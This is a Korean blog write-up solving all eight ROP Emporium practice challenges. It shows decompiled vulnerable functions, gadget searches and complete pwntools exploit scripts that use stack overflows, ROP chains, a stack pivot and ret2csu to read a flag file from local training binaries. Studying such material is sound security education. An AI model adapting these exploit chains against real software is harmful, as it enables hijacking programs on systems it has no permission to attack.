---
title: "[KF-53] ROP Emporium 올클리어"
slug: "rop-emporium"
category: "Knights Frontier"
subcategory: "기타"
tags: [ROP Emporium, ROP, Pwnable]
visibility: public
draft: false
publishedDate: 2026-03-26
---

## 1. ret2win

```c
void pwnme(void)

{
  undefined1 local_28 [32];
  
  memset(local_28,0,0x20);
  puts(
      "For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffe r!"
      );
  puts("What could possibly go wrong?");
  puts(
      "You there, may I have your input please? And don\'t worry about null bytes, we\'re using read ()!\n"
      );
  printf("> ");
  read(0,local_28,0x38);
  puts("Thank you!");
  return;
}
```

### 취약 함수 분석

Ghidra를 사용하여 확인한 " pwnme( ) " 함수이다

배열의 크기는 32칸이 할당되어 있는데 입력은 56개를 받아서 문제가 생긴다

### 페이로드와 실행 결과

그래서 40bytes 크기의 더미데이터를 넘겨주고, ret2win 함수를 호출하도록 해봤다

```python
from pwn import *

p = process('./ret2win')
e = ELF('./ret2win')

ret2win_addr = e.symbols['ret2win']

payload = b'A'*0x20
payload += b'B'*0x8
payload += p64(ret2win_addr)

p.recvuntil(b'>')

p.send(payload)
p.interactive()
```

![exploit 결과](/images/notes/rop-emporium/image-1.png "exploit 결과")

코드 실행 결과이다

정상적으로 ret2win 함수가 호출은 되지만, 플래그 값이 나오지 않고 있다

이 실습에서는 호출 시 스택 정렬이 맞지 않아 문제가 발생했다. x86-64 System V 호출 규약에서 요구하는 정렬을 만족해야 한다.

이 문제는 system() 함수 내부에 있는 movaps라는 명령어 때문이다

이 명령어는 데이터를 옮길 때 스택 주소가 16의 배수가 아니면 에러(SIGSEGV)를 낸다고 한다

이 예제에서는 추가 `ret` 가젯으로 스택 위치를 조정해 정렬을 맞췄다. 필요한 정렬은 호출 시점과 실행 환경에 따라 확인해야 한다.

ROPgadget을 활용하여 " 0x40053e : ret "인 것을 알아냈다

그래서 이 가젯을 추가해서 exploit을 하였다

```python
from pwn import *

p = process('./ret2win')
e = ELF('./ret2win')

ret2win_addr = e.symbols['ret2win']
ret = 0x40053e 

payload = b'A'*0x20
payload += b'B'*0x8
payload += p64(ret)
payload += p64(ret2win_addr)

p.recvuntil(b'>')

p.send(payload)
p.interactive()
```

![exploit 실행 결과](/images/notes/rop-emporium/image-2.png "exploit 실행 결과")

---

## 2. split

```c
void usefulFunction(void)

{
  system("/bin/ls");
  return;
}
```

이러한 함수가 있는 것을 확인하였다

여기서 system 함수의 plt를 얻을 수 있다

그리고 " 0x601060 : /bin/cat flag.txt " 의 주소와 " 0x4007c3 : pop rdi ; ret " 의 주소를 확인했다

이 정보들을 가지고 exploit을 작성하였다

```python
from pwn import *

p = process('./split')
e = ELF('./split')

pop_rdi_ret = 0x4007c3 
bin_cat_flag = 0x601060
system_plt = e.plt['system']
ret = 0x40053e

payload = b'A'*0x20
payload += b'B'*0x8
payload += p64(ret)
payload += p64(pop_rdi_ret)
payload += p64(bin_cat_flag)
payload += p64(system_plt)

p.recvuntil(b'>')
p.sendline(payload)

print(p.recvall().decode())
```

![exploit 실행 결과](/images/notes/rop-emporium/image-3.png "exploit 실행 결과")

---

## 3. callme

문제의 설명을 먼저 읽어보면 callme_one(), callme_two(), callme_three()가 순서대로 호출이 되어야 한다

그리고 x86_64의 경우 callme_one(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d) 이렇게 인자를 넣으라고 설명이 되어있다

그래서 일단 gdb로 확인을 해보았다

![info func](/images/notes/rop-emporium/image-4.png "info func")

callme에 대한 함수가 세개가 있는 것을 확인하였다

그리고 ldd를 활용하여 callme 프로그램이 libcallme.so라는 라이브러리를 참조한다는 것을 알았다

```bash
objdump -d -M intel libcallme.so | grep -A 20 "callme_one"
```

위의 명령어를 사용하여 확인한 결과 각 인자에 대한 값을 비교하는 기능을 하고 있다는 것을 확인하였다

![라이브러리 속 함수](/images/notes/rop-emporium/image-5.png "라이브러리 속 함수")

이제 세가지 인자를 넣어주기 위해 pop pop pop 가젯을 찾고, 각 함수에 해당하는 plt를 구하면 된다

```bash
ROPgadget --binary ./callme | grep "pop .*; pop .*; pop .*;"

# 0x40093c : pop rdi ; pop rsi ; pop rdx ; ret
```

위의 코드처럼 정규 표현식을 활용하여, 가젯을 찾았다

그래서 exploit을 짜보았다

```python
from pwn import *

p = process('./callme')

e = ELF('./callme')
l = ELF('./libcallme.so')

rdi = 0xdeadbeefdeadbeef
rsi = 0xcafebabecafebabe
rdx = 0xd00df00dd00df00d

callme_one = e.plt['callme_one']
callme_two = e.plt['callme_two']
callme_three = e.plt['callme_three']

pop3_ret = 0x40093c
ret = 0x40053e 

payload = b'A'*0x20
payload += b'B'*0x8

# callme_one 호출
payload += p64(pop3_ret)
payload += p64(rdi)
payload += p64(rsi)
payload += p64(rdx)
payload += p64(callme_one)

# callme_two 호출
payload += p64(pop3_ret)
payload += p64(rdi)
payload += p64(rsi)
payload += p64(rdx)
payload += p64(callme_two)

# callme_three 호출
payload += p64(pop3_ret)
payload += p64(rdi)
payload += p64(rsi)
payload += p64(rdx)
payload += p64(callme_three)

p.recvuntil(b'>')
p.sendline(payload)
p.interactive()
```

처음에 인자 세팅을 한번만 진행했었는데, 오류가 났었다

매 함수 호출마다 새로 세팅을 해줘야 했기 때문이다

![exploit 실행 결과](/images/notes/rop-emporium/image-6.png "exploit 실행 결과")

---

## 4. write4

이번 문제는 pwnme 함수가 실행파일이 아니라 라이브러리에 구현되어있다

```c
void pwnme(void)

{
  undefined local_28 [32];
  
  setvbuf(_stdout,(char *)0x0,2,0);
  puts("write4 by ROP Emporium");
  puts("x86_64\n");
  memset(local_28,0,0x20);
  puts("Go ahead and give me the input already!\n");
  printf("> ");
  read(0,local_28,0x200);
  puts("Thank you!");
  return;
}
```

ghidra를 활용하여 pwnme()의 내용을 확인하였다

문제의 설명을 읽어보면, 이번 문제는 " /bin/cat flag.txt " 문자열이 주어지지 않기 때문에 직접 입력해야 하고 " print_file() " 함수를 활용하여 flag.txt의 값을 읽으라고 되어있다

그래서 우선 데이터를 쓸 수 있는 영역을 찾아보았다

![readelf -S 실행 결과](/images/notes/rop-emporium/image-7.png "readelf -S 실행 결과")

쓰기 권한이 있는 여러 영역을 찾았다

이번 문제에서는 " 0x601028 : .data " 영역을 사용해봤다

```bash
$ ROPgadget --binary ./write4 | grep "pop .* ; pop .* ; ret"
0x000000000040068c : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x000000000040068e : pop r13 ; pop r14 ; pop r15 ; ret
0x0000000000400690 : pop r14 ; pop r15 ; ret
0x000000000040068b : pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x000000000040068f : pop rbp ; pop r14 ; pop r15 ; ret
0x0000000000400691 : pop rsi ; pop r15 ; ret
0x000000000040068d : pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret


$ ROPgadget --binary ./write4 | grep "mov .* ; ret"
0x00000000004005e2 : mov byte ptr [rip + 0x200a4f], 1 ; pop rbp ; ret
0x0000000000400629 : mov dword ptr [rsi], edi ; ret
0x0000000000400610 : mov eax, 0 ; pop rbp ; ret
0x0000000000400628 : mov qword ptr [r14], r15 ; ret

# 
# 0x400690 : pop r14 ; pop r15 ; ret
# 0x400628 : mov qword ptr [r14], r15 ; ret
#
```

ROPgadget을 사용하여 찾은 가젯들이다

.data의 주소에 flag.txt 문자열을 넣어야 하기 때문에 위와 같이 두가지 가젯을 활용하였다

```python
from pwn import *

p = process("./write4")
e = ELF("./write4")

data_section = 0x601028 
flag = b'flag.txt'

pop_r14_pop_r15 = 0x400690
mov_r14_r15 = 0x400628    # mov [r14], r15
pop_rdi = 0x400693
ret = 0x4004e6

print_file = e.plt['print_file']

payload = b'A'*0x20
payload += b'B'*0x8
payload += p64(pop_r14_pop_r15)
payload += p64(data_section)
payload += flag
payload += p64(mov_r14_r15)
payload += p64(pop_rdi)
payload += p64(data_section)
# 16byte 정렬은 print_file에서 하기 때문에 호출 직전 위치에 놓는게 좋다
payload += p64(ret)         
payload += p64(print_file)


p.recvuntil(b'>')
p.sendline(payload)
p.interactive()
```

작성한 exploit 문이다

![exploit 실행 결과](/images/notes/rop-emporium/image-8.png "exploit 실행 결과")

---

## 5. badchars

chars 에 필터링이 걸려있을 경우에 rop를 하는 문제이다

문제의 설명을 보면 푸는 방식은 4번과 같지만, 필터링이 추가된 느낌이다

![실행 결과](/images/notes/rop-emporium/image-9.png "실행 결과")

프로그램을 실행시켜보면 다음과 같이 badchars가 ' x (0x78) ', ' g (0x67) ', ' a (0x61) ', ' . (0x2e) ' 라고 알려준다

그래서 exploit 코드를 작성해보았다

```python
from pwn import *

p = process("./badchars")
e = ELF("./badchars")

origin_flag = b'flag.txt'
flag = bytes([b^2 for b in origin_flag])

data_section = 0x601030
xor = 0x400628          # xor byte ptr [r15], r14b ; ret
mov_r13_r12 = 0x400634  # mov qword ptr [r13], r12 ; ret
pop_pop = 0x40069c      # pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
pop_rdi = 0x4006a3      # pop rdi ; ret
pop_r14_r15 = 0x4006a0

print_file = e.plt['print_file']

payload = b'A'*0x20
payload += b'B'*0x8
payload += p64(pop_pop)
payload += flag
payload += p64(data_section)
payload += p64(0)
payload += p64(0)
payload += p64(mov_r13_r12)

# [Step 2] 8글자 모두 XOR 복구 (안전하게 전부 다)
for i in range(8):
    payload += p64(pop_r14_r15)      # pop r14 ; pop r15 ; ret
    payload += p64(2)                # r14 (XOR 값: 2)
    payload += p64(data_section + i) # r15 (복구할 주소)
    payload += p64(xor)              # xor byte ptr [r15], r14b

payload += p64(pop_rdi)
payload += p64(data_section)
payload += p64(print_file)

p.recvuntil(b'>')
p.sendline(payload)
p.interactive()
```

처음에 " .data " 영역의 처음부터 데이터를 작성해보니까 "flag.tzt"로 이상하게 복구가 되었다

코드가 진행하면서 " x "를 쓴 영역이 덮어씌워지기 때문이라고 추측할 수 있었다

그래서 데이터를 쓰는 주소를 ".data "의 시작이 아니라 8바이트를 더한 " 0x601030"으로 설정하니까 정상적으로 실행되었다

![exploit 실행 결과](/images/notes/rop-emporium/image-10.png "exploit 실행 결과")

---

## 6. fluff

이번 문제는 직관적인 가젯을 주지 않아서, 비트연산이나 특이한 명령어를 조합해야 한다

questionableGadgets를 확인해보니 여러가지 가젯이 나왔다

```text
#
# AL = memory[RBX + AL]
# xlat은 rbx가 가리키는 주소를 시작점으로 한다
# AL 레지스터에 들어있는 숫자만큼 떨어진 곳의 1바이트를 읽어와 AL에 저장한다
#
400628:       d7                      xlat   BYTE PTR ds:[rbx]
400629:       c3                      ret

#
# bextr rbx, rcx, rdx
# 소스 : rcx / 컨트롤 : rdx / 결과 : rbx
# rcx에서 rdx만큼 떨어진 곳까지 비트를 잘라서 rbx에 저장한다
# rdx = 0~7비트: 시작지점(index) / 8~15비트: 잘라낼 길이(length)
#
400633:       c4 e2 e8 f7 d9          bextr  rbx,rcx,rdx
400638:       c3                      ret

#
# stos BYTE PTR es:[rdi], al
# al 레지스터에 있는 1바이트 값을 rdi 주소에 저장한다
# rdi값은 자동으로 증가한다
#
400639:       aa                      stos   BYTE PTR es:[rdi],al
40063a:       c3                      ret
```

위의 가젯들을 활용하여 흐름을 짜봤다

한글자씩 가져와서 직접 저장해줘야 한다

하지만 "flag.txt"라는 문자열을 우리가 넣을 수 없기 때문에, 프로그램 안에서 뽑아내서 써야한다

그래서 아래의 pwn 코드를 활용하여 뽑아냈다

```python
from pwn import *

e = ELF('./fluff')

target = "flag.txt"
addrs = []

for char in target:
    # 해당 문자가 포함된 주소 중 하나를 찾음
    addr = next(e.search(char.encode()))
    addrs.append(addr)
    print(f"Char '{char}' found at: {hex(addr)}")

# 결과 예시: [0x4003c4, 0x400231, ...]
```

이후 exploit을 작성하려고 했는데 rdx와 rcx를 pop해주는 가젯이 ROPgadget에서 검색되지 않았다

```text
40062a:       5a                      pop    rdx
40062b:       59                      pop    rcx
40062c:       48 81 c1 f2 3e 00 00    add    rcx,0x3ef2
400633:       c4 e2 e8 f7 d9          bextr  rbx,rcx,rdx
400638:       c3                      ret
```

제작자가 일부터 중간에 흐름을 방해하는 긴 명령어나 바이트를 끼워넣어서 인식이 안되었기 때문이다

그래서 exploit을 짤 때, " add rcx, 0x3ef2 "를 고려해서 작성해야한다

```python
from pwn import *

p = process('./fluff')
e = ELF('./fluff')

target = 'flag.txt'
addrs = []

for char in target:
    #
    # next : 여러개의 결과 값 중 가장 첫 번째 값을 가져옴
    #
    addr = next(e.search(char.encode()))
    addrs.append(addr)

# pop    rdx  
# pop    rcx
# add    rcx,0x3ef2
# bextr  rbx,rcx,rdx
# ret
bextr = 0x40062a 
# 0x3f00 64비트의 길이는 0x40이지만 안전하게 보통 0x3f를 사용한다고 함
set_rdx = 0x3f00

xlat = 0x400628     # xlat   BYTE PTR ds:[rbx]
stos = 0x400639     # stos   BYTE PTR es :[rdi],al

# mov    eax,0x0
# pop    rbp
# ret
mov_eax_0 = 0x400610
pop_rdi = 0x4006a3
data_sec = 0x601030
dummy = 0x00
ret_only = 0x400295
print_file = e.plt['print_file']

payload = b'A'*0x20
payload += b'B'*0x8

payload += p64(pop_rdi)
payload += p64(data_sec)

payload += p64(mov_eax_0)
payload += p64(dummy)

current_al = 0

for i in range(len(addrs)):
    
    payload += p64(bextr)
    payload += p64(set_rdx)
    payload += p64(addrs[i] - current_al - 0x3ef2)

    payload += p64(xlat)
    payload += p64(stos)

    current_al = ord(target[i])

payload += p64(ret_only)
payload += p64(pop_rdi)
payload += p64(data_sec)
payload += p64(print_file)

p.recvuntil(b'>')
p.sendline(payload)
p.interactive()
```

![exploit 실행 결과](/images/notes/rop-emporium/image-11.png "exploit 실행 결과")

처음 짰던 exploit이 계속 실패했었다

알고보니까 payload의 길이가 입력받는 것보다 길어서 문제가 생겼었다

넉넉할 줄 알았는데, 주의해야겠음

---

## 7. pivot

```c
void pwnme(void *param_1)

{
  undefined local_28 [32];
  
  memset(local_28,0,0x20);
  puts("Call ret2win() from libpivot");
  printf("The Old Gods kindly bestow upon you a place to pivot: %p\n",param_1);
  puts("Send a ROP chain now and it will land there");
  printf("> ");
  read(0,param_1,0x100);
  puts("Thank you!\n");
  puts("Now please send your stack smash");
  printf("> ");
  read(0,local_28,0x40);
  puts("Thank you!");
  return;
}
```

처음 입력에 원하는 exploit 내용을 넣고 두번째 입력에서 넣어놓은 곳으로 rsp를 변경시켜줘야 한다

param_1에는 " foothold_function "의 plt를 호출하고, offset을 계산한 다음 ret2win 함수를 실행시키는 exploit이 들어가야한다

```python
from pwn import *

p = process('./pivot')
e = ELF('./pivot')
e2 = ELF('./libpivot.so')

foot_plt = e.plt['foothold_function']
foot_got = e.got['foothold_function']

offset = e2.symbols['ret2win'] - e2.symbols['foothold_function']

mov_rax_rax_ptr = 0x4009c0  # mov rax, qword ptr [rax] ; ret
pop_rax = 0x4009bb          # pop rax ; ret
call_rax = 0x4006b0
add_rax_rbp = 0x4009c4      # add rax, rbp ; ret
pop_rbp = 0x4007c8          # pop rbp ; ret

xchg = 0x4009bd             # xchg rax, rsp ; ret

payload1 = p64(foot_plt)
payload1 += p64(pop_rax) + p64(foot_got)
payload1 += p64(mov_rax_rax_ptr)
payload1 += p64(pop_rbp) + p64(offset)
payload1 += p64(add_rax_rbp)
payload1 += p64(call_rax)

p.recvuntil(b'pivot: ')
param_1 = int(p.recvline().strip(), 16)

payload2 = b'A'*0x20
payload2 += b'B'*0x8
payload2 += p64(pop_rax)
payload2 += p64(param_1)
payload2 += p64(xchg)

p.sendafter(b'> ', payload1)
p.sendafter(b'> ', payload2)

p.interactive()
```

![exploit 실행 결과](/images/notes/rop-emporium/image-12.png "exploit 실행 결과")

---

## 8. ret2csu

우선 문제의 설명에서 나온 " __libc_csu_init() " 부분을 확인해보았다

```text
400680:       4c 89 fa                mov    rdx,r15
400683:       4c 89 f6                mov    rsi,r14
400686:       44 89 ef                mov    edi,r13d
400689:       41 ff 14 dc             call   QWORD PTR [r12+rbx*8]
40068d:       48 83 c3 01             add    rbx,0x1
400691:       48 39 dd                cmp    rbp,rbx
400694:       75 ea                   jne    400680 <__libc_csu_init+0x40>
400696:       48 83 c4 08             add    rsp,0x8
40069a:       5b                      pop    rbx
40069b:       5d                      pop    rbp
40069c:       41 5c                   pop    r12
40069e:       41 5d                   pop    r13
4006a0:       41 5e                   pop    r14
4006a2:       41 5f                   pop    r15
4006a4:       c3                      ret
```

이렇게 rdx, rsi, edi 값을 세팅해주는 쓸만한 부분이 있었다

중간에 call 부분을 어떻게 해결할지 찾아봤다

저 부분에 아무 기능도 없는 " _init " 초기화 함수를 넣어주면 바로 리턴을 해준다고 한다

그래서 " _init " 부분의 주소 값을 찾았지만 위의 코드를 자세히보면 " [ ] " 때문에 주소가 담고 있는 값으로 이동한다

그래서 init의 주소값이 담긴 부분을 찾아야했다

```bash
#
# -s (--full-contents) : 해당 섹션의 내용을 16진수 형태로 보여준다 
# -j : 특정 섹션만 골라서 보여준다
# -j 뒤에 자주 쓰는 섹션들 : 
# .text / .plt / .got / .rodata / .init_array(프로그램 시작 시 실행될 함수가 적힌 곳)
#

$ objdump -s -j .init_array ./ret2csu

# 아래는 결과값
./ret2csu:     file format elf64-x86-64

Contents of section .init_array:
 600df0 00064000 00000000                    ..@.....
```

그래서 주소가 0x600df0인 것을 확인했다

직접 찾았던 _init 부분의 주소는 0x4004d0으로 차이가 있다

하지만 둘 다 아무 기능없는 안전한 함수라는 것은 똑같기 때문에 신경 안쓰고 사용해도 된다

처음 exploit을 작성하고 돌렸는데 값이 다르다고 flag 출력이 안되었다

그래서 register 값을 확인해보니까 아래처럼 rsi의 값이 0이 되었다

```text
(gdb) info registers
rax            0x0                 0
rbx            0x0                 0
rcx            0x7ffff791c5a4      140737346913700
rdx            0xd00df00dd00df00d  -3454841397007486963
rsi            0x0                 0
rdi            0xdeadbeefdeadbeef  -2401053088876216593
```

.init_array 부분에서 rsi의 값이 변하는 것 같았다

하지만 pop rsi 가젯은 존재하기 때문에 따로 값을 넣어주었다

```python
from pwn import *

p = process('./ret2csu')
e = ELF('./ret2csu')

rdi = 0xdeadbeefdeadbeef
rsi = 0xcafebabecafebabe
rdx = 0xd00df00dd00df00d
init_ptr = 0x600df0

gadget1 = 0x400680
gadget2 = 0x40069a

pop_rdi = 0x4006a3      # pop rdi ; ret
pop_rsi_r15 = 0x4006a1  # pop rsi ; pop r15 ; ret
ret2win = e.plt['ret2win']

'''
r15 = rdx
r14 = rsi
r13 = edi
r12 = _init ptr
rbx = 0
rbp = 1
'''
payload = b'A'*0x20
payload += b'B'*0x8

payload += p64(gadget2)
payload += p64(0)
payload += p64(1)
payload += p64(init_ptr)
payload += p64(rdi)
payload += p64(rsi)
payload += p64(rdx)
payload += p64(gadget1)

for _ in range(7):
    payload += p64(0)   

payload += p64(pop_rdi)
payload += p64(rdi)
payload += p64(pop_rsi_r15)
payload += p64(rsi)
payload += p64(0)
payload += p64(ret2win)

p.sendafter(b'> ', payload)
p.interactive()
```

![exploit 실행 결과](/images/notes/rop-emporium/image-13.png "exploit 실행 결과")
